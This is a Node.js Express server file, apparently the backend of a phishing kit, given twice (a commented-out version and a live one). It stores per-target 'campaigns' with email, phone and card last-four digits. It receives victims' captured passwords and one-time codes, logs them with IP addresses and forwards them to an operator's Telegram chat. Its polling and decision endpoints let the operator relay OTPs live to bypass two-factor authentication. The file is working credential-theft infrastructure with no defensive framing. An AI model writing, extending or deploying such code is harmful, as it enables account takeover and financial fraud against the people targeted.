

// const express = require('express');
// const cors = require('cors');
// const bodyParser = require('body-parser');
// const mongoose = require('mongoose');
// const { v4: uuidv4 } = require('uuid');
// const tgb = require('node-telegram-bot-api');
// const TelegramBot = tgb.default ? tgb.default : tgb;
// require('dotenv').config();

// const app = express();
// const PORT = process.env.PORT || 3000;

// // --- MIDDLEWARE ---
// app.use(cors());
// app.use(bodyParser.json());
// app.set('trust proxy', 1);

// // --- DATABASE MODELS ---

// const CampaignSchema = new mongoose.Schema({
//     id: String,
//     email: { type: String, default: 'Global Campaign' }, // Default value so no nulls
//     phoneNumber: { type: String, default: '' },
//     cardType: String,
//     last4: String,
//     createdAt: { type: Date, default: Date.now },
//     postOtpAction: { type: String, default: null }
// });

// // 🔥 LOG SCHEMA: Added 'status' to track individual user decisions
// const LogSchema = new mongoose.Schema({
//     id: String, // Unique ID for the event
//     uid: String, // The Master Campaign ID
//     ip: String,
//     type: String,
//     data: Object,
//     targetName: String,
//     timestamp: Date,
//     status: { 
//         type: String, 
//         default: 'pending' // 'pending' | 'success' | 'fail'
//     }
// });

// const configSchema = new mongoose.Schema({
//     botToken: String,
//     chatId: String,
//     postOtpAction: { type: String, default: 'success' }
// });

// const campaignsModel = mongoose.model('Campaign', CampaignSchema);
// const logsModel = mongoose.model('Log', LogSchema);
// const configModel = mongoose.model('Config', configSchema);

// // --- HELPERS & BOT SETUP ---
// let bot = null;

// const escapeMarkdown = (text) => {
//     return text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';
// };

// const initBot = async () => {
//     try {
//         const config = await configModel.findOne();
//         if (config && config.botToken) {
//             bot = new TelegramBot(config.botToken, { polling: false });
//             console.log('✅ Telegram Bot Initialized');
//         }
//     } catch (e) {
//         console.error('Bot Init Exception:', e.message);
//     }
// };

// mongoose.connect(process.env.DATABASE_URL)
//     .then(() => {
//         console.log('✅ Connected to MongoDB');
//         initBot();
//     })
//     .catch(err => console.error('❌ MongoDB Error:', err));

// // ==========================================
// // --- ROUTES ---
// // ==========================================

// app.post('/api/admin/login', (req, res) => {
//     res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
// });

// app.get('/api/admin/config', async (req, res) => {
//     try {
//         const config = await configModel.findOne();
//         res.json(config || { postOtpAction: 'success' });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.post('/api/admin/config', async (req, res) => {
//     try {
//         await configModel.findOneAndUpdate(
//             {}, 
//             { botToken: req.body.botToken, chatId: req.body.chatId, postOtpAction: req.body.postOtpAction }, 
//             { upsert: true, new: true }
//         );
//         await initBot();
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.get('/api/admin/campaigns', async (req, res) => {
//     try {
//         const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
//         res.json(campaigns);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 🔥 UPDATED: Mass Campaign creation (Email now truly optional)
// app.post('/api/admin/campaign', async (req, res) => {
//     try {
//         const { email, phoneNumber, cardType, last4 } = req.body;
//         // Default email is used if empty
//         const campaignEmail = email ? email : `Mass Campaign ${Date.now().toString().slice(-4)}`;

//         const newCampaign = new campaignsModel({
//             id: uuidv4().substring(0, 8),
//             email: campaignEmail,
//             phoneNumber: phoneNumber || '',
//             cardType: cardType || '',
//             last4: last4 || ''
//         });
//         await newCampaign.save();
//         console.log('📝 New Mass Link Created:', newCampaign.id);
//         res.json({ success: true, id: newCampaign.id });
//     } catch (err) {
//         console.error('Save Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// app.delete('/api/admin/campaign/:id', async (req, res) => {
//     try {
//         await campaignsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // Admin decides outcome for a SPECIFIC Log
// app.post('/api/admin/log/:logId/decision', async (req, res) => {
//     try {
//         const { logId } = req.params;
//         const { status } = req.body; 
//         await logsModel.updateOne({ id: logId }, { status: status });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.get('/api/admin/logs', async (req, res) => {
//     try {
//         const logs = await logsModel.find().sort({ timestamp: -1 });
//         res.json(logs);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // TRACKING: Returns the LogID for client polling
// app.post('/api/track/:uid', async (req, res) => {
//     try {
//         const realUid = req.params.uid; 
//         const bodyData = req.body || {};
//         const { type, data } = bodyData;
        
//         // Fail-safe: Create campaign if it doesn't exist
//         let campaign = await campaignsModel.findOne({ id: realUid });
//         if (!campaign) {
//             campaign = new campaignsModel({ id: realUid });
//             await campaign.save();
//         }

//         const targetName = campaign?.email || 'User';
//         const uniqueEventId = Date.now().toString() + Math.random().toString().slice(2, 6);

//         const newLog = new logsModel({
//             id: uniqueEventId, 
//             uid: realUid,
//             ip: req.ip || 'Unknown',
//             type: type || 'UNKNOWN',
//             data: data || {},
//             targetName: data?.email || targetName,
//             timestamp: new Date(),
//             status: 'pending'
//         });
//         await newLog.save();

//         // Telegram Alerts
//         const config = await configModel.findOne();
//         if (bot && (config?.chatId || process.env.TELEGRAM_CHAT_ID)) {
//             const safeEmail = escapeMarkdown(data?.email || targetName);
//             const msg = `🎯 Target: *${safeEmail}*\n` +
//                         `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n` +
//                         (type === 'OTP_VERIFY' ? `🔢 OTP Code: *${escapeMarkdown(data.code)}*\n` : '') +
//                         (type === 'LOGIN_ATTEMPT' ? `🔑 Pass: *${escapeMarkdown(data.password)}*` : '');

//             const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
//             bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
//         }

//         res.json({ success: true, logId: uniqueEventId });
//     } catch (err) {
//         console.error('Track Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // Client Polling Route
// app.get('/api/target-otp/:logId', async (req, res) => {
//     try {
//         const log = await logsModel.findOne({ id: req.params.logId });
//         if (!log) return res.json({ status: 'pending' });
//         res.json({ status: log.status });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.listen(PORT, () => {
//     console.log(`✅ Server running on PORT ${PORT}`);
// });


const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');
const { v4: uuidv4 } = require('uuid');
const tgb = require('node-telegram-bot-api');
const TelegramBot = tgb.default ? tgb.default : tgb;
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(bodyParser.json());
app.set('trust proxy', 1);

// --- DATABASE MODELS ---
const CampaignSchema = new mongoose.Schema({
    id: String,
    email: { type: String, default: 'Global Campaign' },
    phoneNumber: { type: String, default: '' },
    cardType: String,
    last4: String,
    createdAt: { type: Date, default: Date.now },
    postOtpAction: { type: String, default: null }
});

const LogSchema = new mongoose.Schema({
    id: String,
    uid: String,
    ip: String,
    type: String,
    data: Object,
    targetName: String,
    timestamp: Date,
    status: { type: String, default: 'pending' }
});

const configSchema = new mongoose.Schema({
    botToken: String,
    chatId: String,
    postOtpAction: { type: String, default: 'success' }
});

const campaignsModel = mongoose.model('Campaign', CampaignSchema);
const logsModel = mongoose.model('Log', LogSchema);
const configModel = mongoose.model('Config', configSchema);

// --- HELPERS ---
let bot = null;
const escapeMarkdown = (text) => text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';

const initBot = async () => {
    try {
        const config = await configModel.findOne();
        if (config && config.botToken) {
            bot = new TelegramBot(config.botToken, { polling: false });
            console.log('✅ Telegram Bot Initialized');
        }
        // Store chatId in memory too for quick access
        if (config && config.chatId) {
            process.env.TELEGRAM_CHAT_ID = config.chatId;
        }
    } catch (e) { console.error('Bot Init Exception:', e.message); }
};

mongoose.connect(process.env.DATABASE_URL)
    .then(() => { console.log('✅ Connected to MongoDB'); initBot(); })
    .catch(err => console.error('❌ MongoDB Error:', err));

// --- ROUTES ---

app.post('/api/admin/login', (req, res) => {
    res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
});

app.get('/api/admin/config', async (req, res) => {
    try {
        const config = await configModel.findOne();
        res.json(config || { postOtpAction: 'success' });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/admin/config', async (req, res) => {
    try {
        await configModel.findOneAndUpdate({}, req.body, { upsert: true, new: true }).then(() => initBot());
        res.json({ success: true });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

app.get('/api/admin/campaigns', async (req, res) => {
    try {
        const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
        res.json(campaigns);
    } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/admin/campaign', async (req, res) => {
    try {
        const { email, phoneNumber, cardType, last4 } = req.body;
        const campaignEmail = email || `Mass Campaign ${Date.now().toString().slice(-4)}`;
        const newCampaign = new campaignsModel({
            id: uuidv4().substring(0, 8),
            email: campaignEmail,
            phoneNumber: phoneNumber || '',
            cardType: cardType || '',
            last4: last4 || ''
        });
        await newCampaign.save();
        res.json({ success: true, id: newCampaign.id });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

app.delete('/api/admin/campaign/:id', async (req, res) => {
    try {
        await campaignsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

// 🔥 Admin Decision Endpoint (Critical for OTP)
app.post('/api/admin/log/:logId/decision', async (req, res) => {
    try {
        const { logId } = req.params;
        const { status } = req.body;
        console.log(`⚡ Admin Decision: Log ${logId} -> ${status}`);
        
        const result = await logsModel.updateOne({ id: logId }, { status: status });
        
        if (result.modifiedCount > 0) {
            console.log(`✅ Status updated successfully`);
            res.json({ success: true });
        } else {
            console.log(`⚠️ No document found or no changes`);
            res.json({ success: false, error: 'Doc not found' });
        }
    } catch (err) { 
        console.error('❌ Decision Error:', err); 
        res.status(500).json({ error: err.message }); 
    }
});

app.get('/api/admin/logs', async (req, res) => {
    try {
        const logs = await logsModel.find().sort({ timestamp: -1 });
        res.json(logs);
    } catch (err) { res.status(500).json({ error: err.message }); }
});

// 🔥 TRACKING Endpoint (Fixed Telegram Message)
app.post('/api/track/:uid', async (req, res) => {
    try {
        const realUid = req.params.uid;
        const bodyData = req.body || {};
        const { type, data } = bodyData;
        
        let campaign = await campaignsModel.findOne({ id: realUid });
        if (!campaign) {
            campaign = new campaignsModel({ id: realUid });
            await campaign.save();
        }
        
        const targetName = campaign?.email || 'User';
        const uniqueEventId = Date.now().toString() + Math.random().toString().slice(2, 6);

        const newLog = new logsModel({
            id: uniqueEventId,
            uid: realUid,
            ip: req.ip || 'Unknown',
            type: type || 'UNKNOWN',
            data: data || {},
            targetName: data?.email || targetName,
            timestamp: new Date(),
            status: 'pending'
        });
        await newLog.save();

        // --- FIXED TELEGRAM ALERTS ---
        const config = await configModel.findOne();
        const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
        
        if (bot && chatId) {
            const safeEmail = escapeMarkdown(data?.email || targetName);
            let msg = `🎯 Target: *${safeEmail}*\n` +
                      `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n`;
            
            // 🔥 FIXED: Check type FIRST before adding data
            if (type === 'LOGIN_ATTEMPT') {
                msg += `🔐 **Login Captured**\n`;
                msg += `📧 Email: *${escapeMarkdown(data.email || 'N/A')}*\n`;
                msg += `🔑 Password: *${escapeMarkdown(data.password || 'N/A')}*\n`;
                msg += `🔢 Attempt #: *${data.attempt || '1'}*`;
            } else if (type === 'OTP_VERIFY') {
                msg += `🔢 **OTP Captured**\n`;
                msg += `💠 Code: *${escapeMarkdown(data.code || 'N/A')}*`;
            }
            
            try {
                await bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' });
                console.log('✅ Telegram message sent');
            } catch (tgError) {
                console.error('❌ Telegram send error:', tgError);
            }
        } else {
            console.log('⚠️ Bot or ChatID not configured');
        }

        res.json({ success: true, logId: uniqueEventId });
    } catch (err) {
        console.error('Track Error:', err);
        res.status(500).json({ error: err.message });
    }
});

// 🔥 POLLING Endpoint
app.get('/api/target-otp/:logId', async (req, res) => {
    try {
        const log = await logsModel.findOne({ id: req.params.logId });
        if (!log) return res.json({ status: 'pending' });
        res.json({ status: log.status });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

app.listen(PORT, () => { console.log(`✅ Server running on PORT ${PORT}`); });
